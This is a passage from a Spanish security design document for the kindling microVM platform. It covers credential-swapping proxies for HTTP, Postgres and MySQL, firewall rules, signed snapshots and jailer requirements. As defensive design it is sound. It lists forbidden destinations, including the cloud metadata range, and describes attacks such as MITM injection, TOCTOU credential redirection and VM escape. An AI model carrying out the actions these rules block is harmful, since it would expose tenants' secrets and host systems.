    solo acepta al ejecutable del daemon (`LOCAL_PEERCRED`/`LOCAL_PEERPID` + la ruta de
    su ejecutable), y el daemon, en cada conexión, comprueba que al otro lado está el
    `kling-credproxy` junto al VMM y el de ESE VMM (`--vmm-pid` de su línea de
    órdenes): a un socket plantado no le da nada. `fwd.sock`: solo el ejecutable del
    VMM. `kling-vz` recibe solo `{dominios, si hay base de datos, si todas van a otra
    máquina}` por `PUT /kling/credproxy`; los marcadores ya los pone el daemon en MMDS.
  - **Confinado en `kling-credproxy.sb`** antes de atender nada: su directorio y nada
    más del disco (ni la raíz de kindling, ni los discos ni la memoria de la máquina),
    salida a `*:*` salvo el loopback del Mac (el filtro por dominio lo hace el propio
    proxy, como antes), el socket del broker y trustd para verificar TLS. El perfil de
    `kling-vz` le niega escribir en `machines/<id>/credproxy/` (ni sockets falsos, ni
    el registro, ni el directorio) y leer los cuerpos que el proxy derrama a disco.
  - **Firmado con hardened runtime y sin `get-task-allow`**: medido en el M4, un proceso
    del mismo usuario sin sandbox no consigue su `task_for_pid` (`(os/kern) failure`);
    el mismo testigo con `get-task-allow` sí lo consigue. `build-credproxy.sh` falla si
    la firma no lo dice.
  - Las conexiones de sus aristas credential (`kling db attach`) y de un `-upstream`
    en el loopback del Mac las pide al broker del daemon, que lo reconoce como el
    proxy de la máquina de su VMM (`broker_vz.go`).
  - **Compatibilidad**: con un `kling-vz` que no anuncia `credproxy-split` en
    `/kling/info` (uno anterior), el daemon sigue con el modelo de antes y le da las
    claves a él (`PUT /kling/credentials`). Con uno que lo anuncia y sin
    `kling-credproxy` a su lado, no da ninguna: falla y dice qué instalar.
  Lo que sigue igual: el proceso corre como el usuario del daemon, que ya leía el
  almacén cifrado y la clave maestra; la memoria del invitado vive en otro proceso, así
  que la clave no entra en su volcado de estado ni en un snapshot; ni el proxy ni
  `kling-vz` la escriben a disco ni a su log. Verificado desde dentro del invitado en
  un Mac M4 con kling-hv (la sección 6c de `scripts/92-e2e-mac.sh` y una prueba
  centrada, ver el informe del doc): solo ve el marcador, el dominio resuelve a la
  pasarela, el proveedor recibe la clave real sobre TLS verificado desde dentro del
  perfil (basic-auth 200), eco y eco de `Basic` redactados, HTTPS directo rechazado al
  momento, otro Host 403, la clave no aparece en el log del daemon, de `kling-hv` ni del
  proxy, y sigue funcionando tras reiniciar el daemon (proxy readoptado),
  freeze/thaw y stop/start (proxy nuevo), con el proxy muerto tras stop, freeze y rm.
- **Proxy de credenciales de Postgres** (`kling machine credential -type postgres`,
  `pkg/credproxy/postgres.go`, sin publicar). El mismo modelo con una contraseña de base
  de datos: el invitado recibe el marcador (en `PGPASSWORD`, por ejemplo), su resolver
  contesta el dominio del servidor con la IP del proxy, y el proxy entra en el servidor
  con la clave real. Qué hace y qué exige:
  - **El tramo del invitado va en claro, y es a propósito.** Un `SSLRequest` o
    `GSSENCRequest` recibe `N` (como un servidor sin TLS; como mucho dos), un ClientHello
    directo se cierra. Ese tramo no sale de la máquina (el veth de su netns en Linux, la
    pila gVisor de su `kling-vz` en macOS) y lo que viaja por él es el marcador. El
    proxy pide la contraseña en claro, la compara en tiempo constante con los marcadores
    de TODAS las credenciales Postgres de la máquina y así elige la credencial; después
    exige que el rol sea el de la credencial y, si la credencial fija base de datos, esa.
    Las conexiones de replicación, los parámetros repetidos y los arranques de más de
    10000 bytes se rechazan; las opciones `_pq_.`, la versión 3.1 y las 3.3+ se
    contestan con `NegotiateProtocolVersion` (3.0 o 3.2); 3.0 y 3.2 se hablan tal cual.
  - **Hacia el servidor, TLS verificado por defecto.** Sin `-upstream`, sale por el mismo
    dialer de solo IPv4 públicas que el proxy HTTP (un servidor en la red privada, en
    `169.254/16` o en loopback **se rechaza**, como un DNS envenenado), manda `SSLRequest` y lee la
    respuesta de un byte y sin buffer: una `N` es un fallo, nunca "entonces en claro", y
    lo que un intermediario inyecte detrás de la `S` no se cuela como si viniera dentro
    del TLS (CVE-2021-23214). TLS 1.2+, verificado contra el nombre de la credencial (o
    contra `-tls-server-name`, si el certificado lleva otro) con las raíces del sistema
    más `-ca-file` si se da. La autenticación es SCRAM-SHA-256,
    con `-PLUS` (`tls-server-end-point`) si el servidor lo ofrece, implementada aquí con
    la biblioteca estándar: nonce del servidor que alarga el nuestro, iteraciones entre
    4096 y 1 000 000, y la firma del servidor comprobada antes de dar nada por bueno (un
    `AuthenticationOk` sin ella se rechaza). La contraseña en claro solo va dentro de
    ese TLS verificado. MD5, GSS, SSPI y cualquier otro mecanismo se rechazan.
  - **Upstream fijado por el operador** (`-upstream host:puerto`, `pkg/credproxy/upstream.go`;
    ver [docs/postgres.md](docs/postgres.md)). Para una base de datos en el propio host
    (Docker publica en `127.0.0.1`) o en la LAN/VPC, el operador fija a dónde marca el
    proxy; el invitado sigue conectando al dominio de la credencial y no ve ni elige esa
    dirección. Solo se fija desde el host (CLI o API del daemon). Con ella se admiten el
    loopback y las IPs privadas, pero **nunca** `169.254.0.0/16` (metadatos), `0.0.0.0/8`,
    multicast, `240.0.0.0/4`, `fe80::/10`, `fd00:ec2::254` ni la red de kindling
    (`172.16.0.0/30`, el enlace del invitado, y `172.30.0.0/16`, los veth del host): ahí
    están el propio proxy y los invitados de otras máquinas. Un nombre se resuelve al
    marcar, con el resolver del sistema, y basta una IP prohibida entre sus respuestas
    para no marcar ninguna (`localhost` es siempre el loopback, sin DNS). En macOS
    `kling-vz` está confinado y no llega al resolver del Mac (abrirle el socket de
    mDNSResponder para esto no compensa): el nombre lo resuelve el daemon al entregar
    la credencial (`credproxy.ResolverUpstream`), con la misma regla —una IP prohibida
    o del rango de reenvíos entre las respuestas y no se entrega— y `kling-vz` recibe
    la primera IP, que vuelve a comprobar al marcar. El TLS se verifica contra el
    nombre de la credencial o `-tls-server-name`, no contra la IP. En Linux el proxy es del daemon y marca desde el netns del
    host (su `127.0.0.1` es el del host); en macOS lo hace `kling-vz` con la pila del
    Mac, no con la gVisor del invitado. El TLS sigue siendo verify-full, y la
    cancelación va al mismo upstream con el mismo modo.
  - **El loopback no llega a otras máquinas.** En macOS los invitados se exponen en
    `127.0.0.1` (los reenvíos de `kling-vz`), y un upstream del loopback podía dar con el
    de otra máquina. Los reenvíos se abren **solo** en el rango reservado
    `127.0.0.1:29000-29999` (el daemon rechaza un `kling-vz` que abra otro), y ningún
    upstream del loopback puede apuntar a ese rango: se rechaza al validar y otra vez al
    marcar, en el proceso que marca, que no necesita conocer los reenvíos de las demás
    (sin TOCTOU). Al entregar, el daemon cruza además el puerto con los reenvíos vivos.
    Se eligió un rango y no otra IP de loopback (`127.0.0.2`) porque macOS solo
    configura `127.0.0.1` y dar de alta otra exige root en cada arranque. En Linux no
    hay reenvíos al loopback (al invitado se llega por `172.30.0.0/16`, prohibida; los
    DNAT de cada netns no tocan el tráfico que origina el host; la API del daemon es un
    socket Unix); lo único de kindling que puede escuchar ahí es opcional y HTTP con
    token (gateway MCP o `kling ai up` en `127.0.0.1:8080`), y el proxy no da al
    invitado ni un byte de una conexión cuyo servidor no haya completado SCRAM o TLS
    verificado.
  - **`-upstream-tls disable`, solo con `-upstream`.** Sin `SSLRequest` y sin TLS, y
    entonces **solo** SCRAM-SHA-256: ni `-PLUS` (necesita TLS), ni contraseña en claro,
    ni md5, ni un `AuthenticationOk` sin SCRAM (trust). La contraseña no cruza la red
    (SCRAM prueba que se conoce sin mandarla, y el servidor tiene que probar lo mismo
    con su firma), pero **las consultas y sus resultados sí van en claro** entre el
    proxy y el servidor: para un Docker en el loopback no salen del host; hacia la LAN,
    la CLI lo advierte. Un intermediario en esa red no se lleva la clave, pero puede leer
    y cambiar lo que pasa después de autenticar: para la LAN, mejor TLS con `-ca-file`.
    Un `kling-vz` que no anuncie `postgres-upstream` en `credential_kinds` no recibe
    credenciales que usen estos campos (marcaría el dominio en su lugar).
  - **Upstream que es otra máquina: el modelo A de `kling db`** (`kling db attach`,
    `upstream_machine`, `pkg/credproxy/maquina.go`, `internal/machine/copias_db.go`).
    Una copia de base de datos compartida por agentes de otras microVMs, cada uno por su
    proxy y con su marcador; la contraseña (la de la copia o, mejor, la de un rol de
    `kling db role`; nunca la del golden, que la copia rotó al nacer) se entrega como
    cualquier credencial del agente, cifrada con su id como dato autenticado. Lo que se
    guarda **no es una dirección sino el id de la copia** y el dueño que declara quien la
    entrega: un índice de red se reutiliza en cuanto la copia se para o se borra, y una
    dirección fijada al entregar llevaría la clave y el SQL del agente al invitado de
    otro (TOCTOU). La dirección se pide al daemon **en cada conexión** (y en cada
    `CancelRequest`), que bajo el candado del manager exige que la máquina con ese id
    exacto exista, corra, sea una copia de `kling db` en `ready`, exponga el puerto en
    `kling.ports` y que la copia, el agente y la credencial digan el mismo
    `kling.db.owner`; si algo no cuadra, no se marca. Esa dirección (la IP del netns de
    la copia, en `172.30.0.0/16`) es la **única** excepción a los destinos prohibidos, y
    ni la API ni la CLI la aceptan como texto: `upstream_machine` tiene que ser un id
    hexadecimal (una IP o `host:puerto` no casan), y aun resuelta se comprueba que sea
    una dirección de kindling y nada más (ni la LAN ni el loopback fuera del rango de
    reenvíos). Obliga a `upstream_tls disable` y por tanto a SCRAM-SHA-256: la copia
    tiene que probar que conoce la clave, así que ni un error de resolución llevaría la
    contraseña a otro. **Las sesiones vivas se cortan** (las dos mitades) al congelar,
    pausar, parar, borrar o marcar fallida la copia, al cambiar sus etiquetas de
    `kling db` o las del agente, y al retirar o cambiar la credencial (`kling db detach`,
    `DELETE /machines/{ref}/credentials/{env}`); la sesión se registra antes de
    resolver, así que una invalidación que llegue entre la resolución y el dial también
    la para. No se admite en credenciales de plantilla, y un agente con attach no se
    ramifica (guardián de fork). **En macOS** el proxy vive en el `kling-vz` del agente,
    que no conoce a las demás máquinas y **no recibe nunca una dirección**: pide cada
    conexión al broker de enlaces del daemon, que hace las mismas comprobaciones, marca
    él mismo al reenvío de la copia y le entrega el socket ya conectado (ver §15, "En
    macOS"). El dueño (`kling.db.owner`) es una etiqueta: la frontera sigue siendo el
    daemon. Sin política de autorización, quien tiene su socket puede reetiquetar
    máquinas; con ella ([docs/authz.md](docs/authz.md)) un inquilino solo puede poner su
    propio nombre en `kling.db.owner`, solo apunta `upstream_machine` a máquinas suyas, y
    el proxy exige además el mismo `kling.owner` (el inquilino, que pone el daemon) en
    copia y agente.
  - **El invitado no ve la autenticación de verdad.** Recibe `AuthenticationOk` solo
    tras el del servidor; un error del servidor antes de eso no se reenvía (recibe uno
    propio, 28P01 u 08006, como mucho con el SQLSTATE del servidor) y el log del host solo
    lleva ese código. Después el flujo pasa tal cual en los dos sentidos: **no se
    sustituye nada en él**, ni el marcador ni la clave. La excepción es
    `BackendKeyData`: la clave de cancelación se cambia por una aleatoria, y un
    `CancelRequest` con ella se traduce a la real en una conexión nueva al mismo destino
    y con el mismo modo TLS;
    uno con una clave que el proxy no dio se cierra sin más. Con el protocolo 3.2
    (PostgreSQL 18) la clave es de longitud variable: la falsa tiene la longitud de la
    versión del invitado (4 bytes en 3.0, 32 en 3.2) y la real se guarda tal cual la da
    el servidor, que tiene que ser de SU versión (4 bytes en 3.0, 4-256 en 3.2); un
    segundo `BackendKeyData` o una clave de otra longitud cortan la conexión antes de
    que el invitado reciba nada. Un `NegotiateProtocolVersion` del servidor solo vale
    como primer mensaje, una vez, a una versión menor más baja que la pedida y sin
    opciones rechazadas (el proxy no manda ninguna); cualquier otro es un fallo de
    autenticación. Un `CancelRequest` con una clave de más de 256 bytes se rechaza como
    arranque mal formado.
  - **Límites**: 32 conexiones a la vez por máquina, 10 s para que el invitado mande
    arranque y contraseña y 15 s para toda la autenticación; tras ella no hay plazo de
    inactividad (un pool puede estar horas callado), hay keepalive TCP de 30 s.
  - **Registro**: una línea por conexión (`kind: postgres`) con dominio, rol, base de
    datos, el upstream fijado si lo hay (`upstream`, configuración del operador), método
    con que se autenticó el proxy (`auth`: `scram-sha-256(-plus)`, o `password` si el servidor
    pidió la contraseña en claro dentro de TLS, con un aviso en el log del host una vez por
    credencial), motivo si no llegó, bytes y duración. Nunca la clave, el marcador ni el SQL.
  - **Cómo llega el invitado**: en Linux un DNAT lleva cualquier puerto TCP de la IP del
    proxy que no sea el 53, el 80 ni el 443 a `n.HostIP:5381` (con su FORWARD e INPUT),
    así que el cliente usa el puerto de su cadena de conexión. En macOS, `kling-vz` atiende
    en la pasarela cualquier puerto salvo el 53 y el 80, pero solo en allowlist y con
    alguna credencial Postgres; si no, se rechaza como antes. El daemon pregunta a
    `kling-vz` qué tipos entiende (`credential_kinds` en `/kling/info`) y no le manda
    una credencial Postgres si no dice `postgres`: uno anterior la serviría como HTTP.
  - La clave tiene que ser ASCII imprimible (SASLprep es la identidad para eso).
- **Proxy de credenciales de MySQL y MariaDB** (`kling machine credential -type mysql`,
  `pkg/credproxy/mysql.go`, sin publicar; ver [docs/mysql.md](docs/mysql.md)). El
  modelo y las barreras de Postgres (dialer de solo IPs públicas, `-upstream` con los
  mismos destinos prohibidos y el rango de reenvíos, TLS 1.2+ verify-full, límites de
  conexiones y plazos, registro por conexión con `kind: mysql`), con estas diferencias:
  - **El saludo es del proxy.** En MySQL habla primero el servidor: el proxy manda el
    suyo (versión propia, id de conexión 0, nonce de `crypto/rand`, sin `CLIENT_SSL`,
    sin compresión, sin `LOCAL INFILE`, sin atributos de conexión). El invitado prueba
    el marcador con `mysql_native_password` o la ruta rápida de `caching_sha2_password`
    (cualquier otro método recibe un `AuthSwitchRequest` a native con el mismo nonce);
    el proxy calcula la prueba de **todos** los marcadores MySQL y compara en tiempo
    constante. Después, el usuario de la credencial y, si la fija, la base de arranque.
  - **Hacia el servidor**, el saludo se lee con su longitud exacta y sin buffer, y el
    TLS empieza tras el `SSLRequest`: lo que un intermediario inyecte tras el saludo
    cae dentro del handshake. Un servidor sin `CLIENT_SSL` es un fallo. La clave va por
    `caching_sha2_password` (si el servidor pide la autenticación completa, en claro
    dentro del TLS verificado) o `mysql_native_password`; `mysql_clear_password`, solo
    dentro del TLS; nada más.
  - **`-upstream-tls disable`** (solo con `-upstream`) admite solo lo que no manda la
    clave (native y la ruta rápida). **Es más débil que en Postgres**: MySQL no tiene
    nada como la firma del servidor de SCRAM, así que el servidor no prueba que conoce
    la clave; quien conteste en la dirección fijada se queda con las consultas y con un
    scramble (atacable por diccionario si la clave fuera débil). El intercambio RSA con
    la clave pública del propio servidor no se implementa: no lo autentica.
  - **Capacidades**: se empalman bytes, así que el servidor tiene que tener las que
    cambian el formato y eligió el invitado; si no, error propio antes de mandar la clave.
  - **Errores**: nada del servidor llega al invitado antes del OK (recibe 1045 o 2003
    propios, como mucho con el código numérico del servidor).
  - **`KILL QUERY` no se mapea** (exigiría reescribir SQL): con el id del saludo (0) no
    cancela nada; con el de `CONNECTION_ID()`, por el proxy, sí.
  - **La base no es una frontera** en MySQL (`USE otra`): lo es el `GRANT` del usuario.
  - **A qué puerto**: con credenciales de los dos tipos en una máquina, MySQL es el 3306
    y ninguna Postgres puede usarlo (en Linux, un DNAT propio del 3306 a
    `n.HostIP:5382`, con su FORWARD e INPUT; en macOS, `kling-vz` ve el puerto). El
    daemon no manda una credencial MySQL a un `kling-vz` que no anuncie `mysql`.
  - `kling db attach` (upstream que es otra máquina) no se admite con MySQL: sin prueba
    del servidor, una resolución equivocada llevaría el scramble a otro invitado.
- **Credencial HTTP con `-upstream` fijado por el operador** (`pkg/credproxy/upstream.go`).
  Es la salida de una réplica de modelo hacia un destino privado sin abrirle ruta IP: la
  réplica habla HTTP con un nombre reservado (`l3.kindling.internal`, por ejemplo) que su
  resolver desvía al proxy; el proxy cambia el marcador por la clave y marca **la
  dirección fijada**, nunca el dominio. Topología prevista: réplica → proxy de
  credenciales de su máquina → gateway de IA en el loopback del host (con un token de
  inquilino acotado a `POST /v1/chat/completions`, su cuota y sus `limits`) → vLLM (con
  `auth` desde fichero y TLS). La clave del vLLM no sale del gateway y la réplica ni
  siquiera tiene el token: lleva un marcador.
  - **Los mismos vetos que Postgres**, al validar y al marcar: metadatos y todo el
    link-local, «esta red», multicast, los rangos internos de kindling (enlace del
    invitado y veth del host) y, en el loopback, el rango de reenvíos
    (`ForwardPortMin`-`ForwardPortMax`). Un nombre se resuelve al marcar y basta una IP
    prohibida entre sus respuestas para no marcar ninguna.
  - **`-allow-request` obligatorio.** El proxy es un oráculo de la clave; hacia un
    servicio del host o de la VPC solo lo acota la lista de peticiones. El razonamiento
    que hacía inocuo el loopback en Postgres (un servicio HTTP no completa SCRAM) aquí no
    vale: lo que protege el resto del loopback es el rango de reenvíos vetado y `allow`.
  - **`-upstream-tls disable` solo hacia el loopback del host** (una IP de loopback o
    `localhost`; un nombre no, porque no se sabe al validar a dónde resolverá): la clave
    va en una cabecera y fuera del host cruzaría la red en claro. Hacia la VPC, TLS
    verificado contra `-tls-server-name` o el dominio (nunca contra la IP del upstream),
    con las raíces del sistema más `-ca-file`.
  - **Un destino por dominio**: todas las credenciales HTTP de un dominio comparten
    upstream y TLS (el proxy elige la salida por el `Host`).
  - **El invitado no ve la dirección fijada**, ni en un error (va al log del daemon y al
    registro de auditoría, campo `upstream`).
  - **El almacén sube a la v4** (`KLCS 4`) en cuanto hay una así: un kling anterior que
    no la entendiera mandaría la clave al dominio. Las copias `.vN.bak` anteriores no la
    llevan (tras volver atrás falta y hay que darla otra vez: fallar cerrado). Sin
    upstream, una credencial HTTP no cambia.
  - **Lo que no resuelve**: el texto de varios inquilinos hacia un vLLM compartido pasa
    por superficie común (caché de prefijos, logs del vLLM); kindling no lo separa.
- **Tres clases de secreto, y ninguna sustituye a las otras.**

  | Clase | Qué es | Dónde vive | Quién lo ve |
  |---|---|---|---|
  | A · clave de entrada de una réplica | lo que una réplica exige a quien le habla (`auth` del bloque del modelo, modo `replica_auth: key`) | el dorado lleva solo su verificador (SHA-256); el gateway añade la clave desde `auth.file` | el gateway |
  | B · secreto de salida | credencial del proxy (`secrets[].deliver: credential`, `kling template credential`) | cifrado en el almacén del daemon | nadie dentro: el invitado lleva un marcador |
  | C · secreto en claro | lo que el servicio necesita leer (`deliver: mmds`, `kling machine secret`) | MMDS de la máquina viva, tras restaurar; la réplica queda marcada y con `idle: remove` o `pause` | el invitado, y quien lo comprometa |

- **Los dos modos de `replica_auth`** (el puerto de una réplica no lo alcanza otra
  microVM ni la LAN, pero en Linux lo alcanza **cualquier proceso local del host, de
  cualquier uid**, y en macOS es un reenvío en `127.0.0.1` que alcanza cualquier proceso
  del Mac):
  - `network`: la réplica no exige clave y autentica el gateway. Solo para un host
    **dedicado** a kindling (nadie más ejecuta código en él) o desarrollo en el Mac.
  - `key`: la réplica exige su clave de entrada (clase A). Para un host compartido o
    multiusuario, macOS fuera de desarrollo y cualquier backend que sirva datos de un
    inquilino. Rotarla pide dorado nuevo.
  - Vacío se deduce del bloque: `key` si lleva `auth`, `network` si no. `key` sin `auth`
    y `network` con `auth` son errores; `network` en macOS, o en Linux con inquilinos, es
    un aviso al cargar.
  - **No se promete**: frente a root del host, nada; en modo `network`, frente a
    cualquier proceso local que abra una conexión al puerto de la réplica. Acotarlo por
    uid en el daemon está fuera de esta versión.

### 8. Ejecutar comandos dentro es opt-in y se decide al arrancar

`kling exec`, `kling cp` y los sandboxes ejecutan y escriben dentro de una microVM.
Solo existen en máquinas creadas con `allow_exec`, que viaja en la línea de comandos
del kernel: la escribe el host, el invitado no puede concedérsela, y sin ella las
rutas `/exec` y `/files` del agente no están registradas. Se congela con la memoria,
así que un snapshot de servicio (sin ella) nunca da máquinas que ejecuten, y el
daemon se niega a crear un sandbox desde él. El daemon no se fía del flujo del
agente: recorta la salida a los topes y valida cada evento. Los sandboxes nacen sin
red y se destruyen al vencer su TTL.

**Quién llega al agente desde el host (Linux).** El agente no autentica: da por host
lo que le llega por su ruta por defecto, y en Linux cualquier proceso del host alcanza
la IP de cada máquina (`172.30.X.2`). Sin más, un usuario local sin acceso al socket
ejecutaba como root en cualquier máquina con `allow_exec`, sin pasar por el daemon ni
por su autorización. Por eso el daemon pone en el `OUTPUT` del host la cadena
`KL-ACCESO` (`internal/net/firewall.go`, `reglasAcceso`): hacia `172.30.0.0/16` solo
abren conexión al agente (8080) y al lado host de los veth (`172.30.X.1`: resolver,
proxies de credenciales y de aristas de grafo) root, el uid y el gid del daemon y el
usuario y el grupo a los que cede el socket (`-socket-user` o `SUDO_UID`), que ya
mandan sobre el daemon. Cualquier otro recibe un rechazo. Los puertos de servicio de
cada máquina (`kling db`, `kling.ports`) siguen abiertos a todo el host, como dice
[`docs/db.md`](docs/db.md): ahí la frontera es la clave de cada servicio. Desde fuera
del host (un vecino de la LAN que enrute `172.30.0.0/16`, un contenedor con red
puente) el agente y el lado host de los veth se descartan en `FORWARD` e `INPUT`. Con
dos daemons en un host, la cadena es de los dos: cada uno añade sus permisos y ninguno
la vacía. Un `firewalld --reload` que la borre se repone en el siguiente arranque de
máquina, como las reglas de `INPUT`.

Los **grafos precalentados** del frontal de sandboxes (`ext/sandbox`, #57) se reparten
entre inquilinos con las mismas reglas que las máquinas precalentadas: un grafo es de un
inquilino solo si TODAS sus máquinas llevan su etiqueta `tenant` (y el `kling.graph` de
ese grafo, que pone el daemon y nadie cambia); uno mezclado por dos reclamaciones a la
vez no es de nadie, no se entrega y se borra. Sus nodos admiten `exec`, ficheros y shell
del dueño del grafo entero, nada más. Una plantilla de grafo no puede llevar aristas
`credential` (la clave viajaría con la plantilla), ni volúmenes o carpetas del host en
sus nodos (serían los mismos en todas las instancias, un canal entre inquilinos), ni
nodos `lazy` (nacerían sin la etiqueta de su dueño).

Con la autorización del daemon activa ([`docs/authz.md`](docs/authz.md)), el frontal y el
fondo de `ext/sandbox` necesitan la identidad `admin`: guardan y leen plantillas en
`/store` y reparten con `SetLabels` (`PUT /machines/{ref}/labels`) máquinas y grafos que
no son de ningún inquilino del daemon.

### 9. Snapshots firmados

Cada snapshot dorado lleva un HMAC-SHA256, con una clave que solo existe en su
host y solo lee root (`$KLING_ROOT/secrets/snapshot.key`), sobre los hashes de sus
ficheros y la política con la que nacen las instancias: exec, red, dominios
permitidos y volúmenes. Los sha256 solos detectaban corrupción; la firma detecta
además manipulación —cambiar el overlay y su hash a la vez, o encender exec en el
`meta.json`— y snapshots traídos de otro host. La firma se exige por defecto: un
dorado sin firma (de antes de las firmas, copiado de otro sitio o con la firma y los
digests quitados del `meta.json`) no se restaura, y el error dice cómo rehacerlo.
`daemon.require_signed off` (o `KLING_REQUIRE_SIGNED=0`) vuelve a aceptarlos;
`KLING_REQUIRE_SIGNED=1` manda sobre la configuración. Un dorado firmado sin ningún
digest se trata como corrupto.

Desde la firma v2 (`v2:<hex>` en `meta.json`, `schema: 3`) también cubre las etiquetas
(`kling.ports`, `kling.owner`), `mem_max_mib`, `cpu_pct`, los nombres del entorno y el
digest del `mem.file` (`mem_digest`, en árbol: no lee los huecos de la memoria
perforada), que se comprueba como el del overlay la primera vez que se restaura el
dorado tras arrancar el daemon. Las credenciales de una plantilla no van en la firma:
viven en su almacén sellado con AEAD. Al arrancar, el daemon re-firma en v2 los dorados
con firma v1 cuya firma y digests siguen cuadrando (calcula entonces el `mem_digest`, que la
v1 no tenía) y deja `secrets/signatures-v2`; desde entonces una firma v1 se rechaza: es un
`meta.json` viejo puesto de vuelta, y la v1 no cubre etiquetas ni topes. Lo que se cambió
en un dorado v1 antes de migrarlo (sus etiquetas, o su `mem.file`) no se puede ver: la v1
no lo cubría. Con `require_signed off` una v1 se sigue comprobando como antes. Un kling anterior rechaza los
`meta.json` de schema 3: volver a una versión vieja obliga a rehacer esos dorados.

### 10. El proxy al invitado solo llega al puerto del agente

`POST /machines/{ref}/guest` solo alcanza el puerto 8080 del invitado, salvo los
que la máquina declare en su etiqueta `kling.ports`. Antes llegaba a cualquier
puerto, y con él a servicios internos de la microVM que nadie había decidido
exponer.

`kling.ports` es una etiqueta corriente, no una reservada del daemon: la pone quien crea
la máquina (`run -p`, `-label`, las plantillas y extensiones que la llevan) o la
reetiqueta (`PUT /machines/{ref}/labels`); con política de autorización, el inquilino
dueño de esa máquina, en ella y en ninguna otra. Lo que abre un puerto ahí:

- el proxy al invitado (`POST /machines/{ref}/guest`) llega a ese puerto;
- en macOS, `kling-vz`/`kling-hv` abren su reenvío en `127.0.0.1` del Mac, que solo acepta
  procesos del mismo usuario (§22);
- las aristas de grafo y las credenciales de `kling db` con `upstream_machine` solo
  marcan a un puerto que el destino declare ahí.

Siempre hacia la IP de esa misma máquina: declarar un puerto no da paso a otra máquina ni
al host, solo expone lo que el propio invitado sirve a quien ya puede hablar con él. Un
servicio interno del invitado sin autenticación (un panel, un depurador) queda al alcance
de quien llegue al proxy o al reenvío en cuanto su puerto está en la lista, así que
publicar un puerto es decidir que ese servicio se expone. En un dorado, `kling.ports` va
en la firma v2 (§9): editar el `meta.json` para exponer más no pasa la verificación.
Reetiquetar `kling.ports` corta las sesiones de proxy que dependían de la lista anterior.

### 11. Jailer obligatorio por defecto en Linux

En Linux, `kling run`/`kling daemon` **se niegan a arrancar una máquina nueva** si no
encuentran el binario `jailer` y el usuario de servicio sin privilegios (con el grupo
`kvm`) listos, en vez de arrancar sin jailer en silencio como hacía antes. El mensaje de
error dice exactamente qué falta y cómo arreglarlo
(`scripts/20-install-firecracker.sh`, o crear el usuario/grupo). `KLING_JAILER=0` sigue
existiendo como salida explícita — el daemon avisa **una vez, en el log de arranque**
("SECURITY WARNING") cuando se usa — y `KLING_JAILER=1` fuerza jailer y da un error claro
si falta el binario en vez de un fallo de `exec` críptico. La decisión se toma una vez por
proceso al arrancar el daemon: instalar jailer o crear el usuario con el daemon ya en
marcha no lo destraba hasta reiniciarlo. Solo afecta a arranques **nuevos**
(`run`, restaurar un snapshot, `thaw`); una máquina ya en marcha, en pausa o congelada no
se ve afectada, ni tampoco los comandos de solo lectura (`ps`, `logs`, …). macOS/`kling-vz`
no usa jailer y no se ve afectado por nada de esto.

Tener el binario y correr como root **no basta**: sin el usuario de servicio, jailer
lanzaría Firecracker con `--uid 0`, y como root el VMM puede escribir, a través de los
enlaces duros del jail, sobre el kernel, las bases y los dorados que comparten todas las
microVMs. Antes se arrancaba así con un aviso; ahora es un bloqueo más, con el comando
para crear el usuario. `KLING_JAILER=1` sigue forzando ese modo para quien lo acepte, y
deja un «SECURITY WARNING» en el log de arranque.

El daemon habla con cada VMM por `<jaula>/run/firecracker.socket`, y `run/` es del VMM.
En cada conexión abre el socket sin seguir enlaces y exige, por `SO_PEERCRED`, que el
proceso que atiende tenga por raíz esa misma jaula: un VMM que cambiara su socket por
un enlace al de otra máquina no recibe las órdenes de esa otra.

**Con `KLING_JAILER=0` las microVMs dejan de estar separadas entre sí, no solo del
host.** Sin jailer todos los Firecracker corren con `setpriv` bajo el **mismo** usuario de
servicio (§2), sin chroot. Ese usuario es dueño del directorio de cada máquina, y en él
está el socket de la API de su VMM (`machines/<id>/fc.sock`). Un VMM que escape
de su invitado tiene, por tanto, lo que tendría el daemon frente a cualquier otra
microVM: puede controlar su VMM por la API (pausarla, volcar su memoria, cambiar sus
discos) y leer o escribir sus overlays, volúmenes en escritura y volcados. La comprobación
de `SO_PEERCRED` del párrafo anterior exige una jaula y no se aplica sin ella. Siguen en
pie el `no_new_privs`, las cero capacidades y lo que es de root (bases, dorados,
`secrets/`), pero el radio de un escape pasa de una máquina a todas las del host. Por eso
`KLING_JAILER=0` es una salida temporal para un host de una sola persona, no un modo para
mezclar cargas de distinta confianza, y con política de autorización equivale a quitar la
separación entre inquilinos.

**En macOS no hay jailer, y el sandbox no siempre está.** `kling-vz` y `kling-hv` se confinan
con `sandbox_init` justo antes de crear la VM (§22), y **no se confinan** (el proceso queda
con todo lo del usuario del Mac) cuando: el daemon no les pasa `KLING_VZ_CONFINE_ROOT`
(un `kling-vz` lanzado a mano, o un daemon anterior), cuando `KLING_VZ_NO_SANDBOX=1`, y
en cualquier momento anterior a crear la VM (la carga del volcado, la red y la API van sin
perfil). Cada caso queda en el log del VMM (`not confined`, `WARNING: not confined`).
Un VMM de Mac sin sandbox es equivalente a un Firecracker con `KLING_JAILER=0`: un escape
del invitado alcanza todo lo que alcanza el usuario. Pendiente: hoy un `snap.file` cargado
todavía puede decidir qué rutas de disco o de kernel abre el VMM en el siguiente arranque; que el
daemon las reapunte todas y el VMM rechace las que no, va en un cambio aparte. Los binarios salen firmados con
hardened runtime (sin JIT, sin `DYLD_*`, sin bibliotecas sin firmar) y `kling-hv` con
`-fstack-protector-strong`.

### 12. Admisión por disco y por presión de memoria

El daemon rechaza máquinas nuevas cuando queda poco disco bajo `$KLING_ROOT` o
cuando el host está bajo presión de memoria según PSI, antes de arrancarlas. Un
invitado no puede llenar el disco del host a base de que se creen máquinas.

En macOS, donde una VM solo ocupa lo que su invitado toca y la presión llega tarde,
además se acota lo **declarado**: la suma de `mem_mib` (o `mem_max_mib`) de las
máquinas con VMM vivo y de las que arrancan no pasa de `KLING_MEM_OVERCOMMIT` veces la
RAM física (4 por defecto; 0 lo apaga). Al pasarse, el daemon congela ociosas e
intenta otra vez, como con la presión; si no, 507.

### 13. Carpetas compartidas: el host sirve, el invitado es hostil

`kling run -share` mete un directorio del host dentro de una microVM (diseño en
[docs/compartir.md](docs/compartir.md)). Dos modos, dos superficies:

- **copy** no abre nada nuevo: el daemon valida un tar (solo directorios,
  ficheros regulares y enlaces relativos que no salen del árbol ni atraviesan
  otros enlaces; ni rutas absolutas, ni `..`, ni enlaces duros, dispositivos o
  FIFOs; tamaño y número de entradas acotados), lo extrae en un directorio
  privado, construye un ext4 y lo engancha de SOLO LECTURA al VMM, como un volumen
  compartido.
- **ro/rw** sirve un directorio del host en vivo. El kernel del invitado habla
